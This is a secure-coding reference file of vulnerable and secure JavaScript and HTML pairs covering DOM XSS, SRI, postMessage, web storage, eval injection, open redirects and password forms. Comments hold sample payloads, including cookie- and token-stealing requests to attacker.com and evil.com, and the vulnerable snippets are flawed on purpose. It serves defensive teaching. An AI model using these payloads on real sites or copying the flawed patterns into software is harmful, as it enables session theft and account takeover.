<!-- SPDX-License-Identifier: CC-BY-SA-4.0 -->
<!-- SPDX-FileCopyrightText: Lufox Digital GmbH -->

# Frontend Security — Code Examples

Detail file for `frontend-security.md`. Open it when writing up a finding or a
fix and you need the vulnerable/secure code pair for a section. The main
document holds the rules, sinks/sources, and detection patterns.
Fragments assume surrounding app code defines names such as `action`,
`childFrame`, `response`, and `renderCart`.

## 1. DOM-Based XSS

Vulnerable — untrusted source reaches an HTML/code sink:

```javascript
// innerHTML with location.hash
// URL: https://example.com/#<img src=x onerror=alert(document.cookie)>
const userContent = decodeURIComponent(location.hash.substring(1));
document.getElementById('output').innerHTML = userContent;

// document.write with location.search
const params = new URLSearchParams(location.search);
document.write('<h1>Hello, ' + params.get('name') + '</h1>');

// eval with location.hash  (URL: https://example.com/#alert(document.cookie))
eval(location.hash.substring(1));

// setTimeout with a string built from user input
// Attacker: ?action=");alert(document.cookie);//
const action = new URLSearchParams(location.search).get('action');
setTimeout('handleAction("' + action + '")', 1000);

// jQuery .html() and outerHTML with user input
$('#content').html(location.hash.substring(1));
document.getElementById('widget').outerHTML =
  new URLSearchParams(location.search).get('tpl');
```

Secure — text sinks, DOM construction, function references, DOMPurify only
when HTML rendering is genuinely required:

```javascript
document.getElementById('output').textContent =
  decodeURIComponent(location.hash.substring(1));

const heading = document.createElement('h1');
heading.textContent = 'Hello, ' + new URLSearchParams(location.search).get('name');
document.body.appendChild(heading);

setTimeout(() => handleAction(action), 1000);   // function, never a string
$('#content').text(location.hash.substring(1)); // .text(), not .html()

import DOMPurify from 'dompurify';
document.getElementById('output').innerHTML =
  DOMPurify.sanitize(decodeURIComponent(location.hash.substring(1)));
```

Assign a validated URL through the DOM property, not an HTML string (§1):

```javascript
const link = document.createElement('a');
link.href = url.href;          // property assignment, no attribute parsing
link.textContent = label;
container.appendChild(link);
```

## 2. Subresource Integrity (SRI)

Generate hashes (`sha384` is the default; `sha256` and `sha512` are also
supported):

```bash
cat library.js | openssl dgst -sha384 -binary | openssl base64 -A
shasum -a 256 library.js | awk '{print $1}' | xxd -r -p | base64
npx ssri library.js   # or the srihash.org web tool
```

```html
<!-- VULNERABLE: no integrity check; a CDN compromise serves malicious code -->
<script src="https://cdn.example.com/jquery-3.7.1.min.js"></script>
<link rel="stylesheet" href="https://cdn.example.com/bootstrap-5.3.0.min.css">

<!-- SECURE: browser verifies the hash before executing/applying -->
<script
  src="https://cdn.example.com/jquery-3.7.1.min.js"
  integrity="sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/uxy9rx7HNQlGYl1kPzQho1wx4JwY8wC"
  crossorigin="anonymous"
></script>
<link
  rel="stylesheet"
  href="https://cdn.example.com/bootstrap-5.3.0.min.css"
  integrity="sha384-T3c6CoIi6uLrA9TneNEoa7RxnatzjcDSCmG1MXxSR1GAsXEV/Dwwykc2MPK8M2HN"
  crossorigin="anonymous"
>
<!-- Multiple algorithms may be listed for fallback:
     integrity="sha256-abc123... sha384-def456..." -->
```

## 3. postMessage

Vulnerable — no origin check, wildcard `targetOrigin`, string assumption (§3):

```javascript
window.addEventListener('message', function (event) {
  document.getElementById('output').innerHTML = event.data; // any origin
});

// Attacker page:
const target = document.getElementById('target').contentWindow;
target.postMessage('<img src=x onerror=alert(document.cookie)>', '*');

// Wildcard targetOrigin: if the child navigates away, the secret goes
// to whoever now occupies the frame.
childFrame.postMessage({ token: '<EXAMPLE-REDACTED>' }, '*');

// Assumes a string, then evaluates it:
window.addEventListener('message', function (event) {
  if (event.origin !== 'https://trusted.com') return;
  eval('config = ' + event.data);
});
```

Secure — origin allowlist, type/shape validation, safe sink, explicit
`targetOrigin`:

```javascript
window.addEventListener('message', function (event) {
  const allowedOrigins = ['https://trusted-partner.com', 'https://app.example.com'];
  if (!allowedOrigins.includes(event.origin)) return;
  if (typeof event.data !== 'string') return;
  document.getElementById('output').textContent = event.data;
});

childFrame.postMessage(
  { action: 'updateSettings', theme: 'dark' },
  'https://trusted-child.example.com'  // delivered only on this origin
);
```

## 4. Client-Side Storage

```javascript
// VULNERABLE: tokens and PII in Web Storage — any XSS reads them all.
// new Image().src = 'https://attacker.com/steal?t=' + localStorage.getItem('auth_token');
localStorage.setItem('auth_token', response.jwt);
localStorage.setItem('refresh_token', response.refreshToken);
sessionStorage.setItem('user_email', user.email);
sessionStorage.setItem('user_ssn', user.ssn);
sessionStorage.setItem('credit_card', user.cardNumber);
```

Secure — `httpOnly` cookie auth, server-side state, preferences only (§4):

```javascript
fetch('/api/data', { method: 'GET', credentials: 'include' });

localStorage.setItem('theme', 'dark');            // acceptable: no secret
localStorage.setItem('language', 'en');
localStorage.setItem('sidebar_collapsed', 'true');

// Cart/discount state from the server, not localStorage:
fetch('/api/cart', { method: 'GET', credentials: 'include' })
  .then(r => r.json()).then(cart => renderCart(cart));
```

## 7. Dynamic Code Execution

```javascript
// VULNERABLE: eval / Function / template construction from user input
// ?calc=fetch('https://evil.com/steal?c='+document.cookie)
const result = eval(new URLSearchParams(location.search).get('calc'));

const fn = new Function('a', 'b', 'return a ' + getUserInput() + ' b');
// input: "+ 0; fetch('https://evil.com/steal?c='+document.cookie); //"

const greeting = eval('`Hello, ${name}!`');       // name re-parsed as code
const render = new Function('data', 'return `' + getUserInput() + '`');
// input: ${constructor.constructor("alert(1)")()}
```

Secure — restricted expression parser (mathjs, expr-eval,
math-expression-evaluator) or operation allowlist, function-reference timers (§7):

```javascript
import { evaluate } from 'mathjs'; // with a restricted configuration
try {
  document.getElementById('result').textContent =
    String(evaluate(new URLSearchParams(location.search).get('calc')));
} catch (e) {
  document.getElementById('result').textContent = 'Invalid expression';
}

const OPERATIONS = {
  add: (a, b) => a + b,
  subtract: (a, b) => a - b,
  multiply: (a, b) => a * b,
  divide: (a, b) => (b !== 0 ? a / b : NaN),
};
if (operation in OPERATIONS) console.log(OPERATIONS[operation](2, 3));

setTimeout(() => handleAction(sanitizedInput), 1000);
setInterval(() => pollServer(), 5000);
```

## 8. Client-Side Open Redirects

```javascript
// VULNERABLE: navigation target straight from the query string
// ?redirect=https://evil.com/phishing   or   ?redirect=javascript:alert(document.cookie)
window.location.href = new URLSearchParams(location.search).get('redirect');
window.location.assign(new URLSearchParams(location.search).get('next'));
window.location.replace(new URLSearchParams(location.search).get('return'));
```

```html
<!-- VULNERABLE: user input rendered into a meta refresh -->
<meta http-equiv="refresh" content="0;url=USER_INPUT_HERE">
```

Secure — parse, check scheme and origin, return the parsed `href`:

```javascript
function safeRedirect(userUrl, allowedOrigins) {
  try {
    const parsed = new URL(userUrl, window.location.origin);
    if (!['http:', 'https:'].includes(parsed.protocol)) return '/';
    if (!allowedOrigins.includes(parsed.origin)) return '/';
    return parsed.href;
  } catch (e) {
    return '/';
  }
}

// Usage: window.location.href = safeRedirect(target,
//   ['https://app.example.com', 'https://accounts.example.com']);

function safeRelativeRedirect(userPath) {
  try {
    const parsed = new URL(userPath, window.location.origin);
    if (parsed.origin !== window.location.origin) return '/';
    // blob:https://app.example.com/<id> has the page's origin too
    if (!['http:', 'https:'].includes(parsed.protocol)) return '/';
    // Return the parsed absolute URL, never a path: the browser parses the
    // returned string again, and '/.//evil.com' has the path '//evil.com'
    return parsed.href;
  } catch (e) {
    return '/';
  }
}
```

## 9. Password Forms Submitted as GET

```html
<!-- VULNERABLE: no method, so a native submit is a GET with the
     passwords in the URL -->
<form id="change-password">
  <input name="username" autocomplete="username">
  <input type="password" name="current_password">
  <input type="password" name="new_password">
  <button type="submit">Change password</button>
</form>
<script type="module" src="/js/app.js"></script> <!-- preventDefault + POST JSON -->
```

```html
<!-- SECURE: POST, and unusable until the handler exists -->
<form id="change-password" method="post">
  <noscript><p>This form requires JavaScript.</p></noscript>
  <input name="username" autocomplete="username">
  <input type="password" name="current_password">
  <input type="password" name="new_password">
  <!-- autocomplete="off": Firefox otherwise restores the enabled state on reload -->
  <button type="submit" disabled autocomplete="off">Change password</button>
</form>
```

```javascript
// Register the handler first, then enable the button.
const form = document.getElementById('change-password');
form.addEventListener('submit', (event) => {
  event.preventDefault();
  // ... fetch('/api/...', { method: 'POST', body: JSON.stringify(...) })
});
form.querySelector('button[type="submit"]').disabled = false;
```
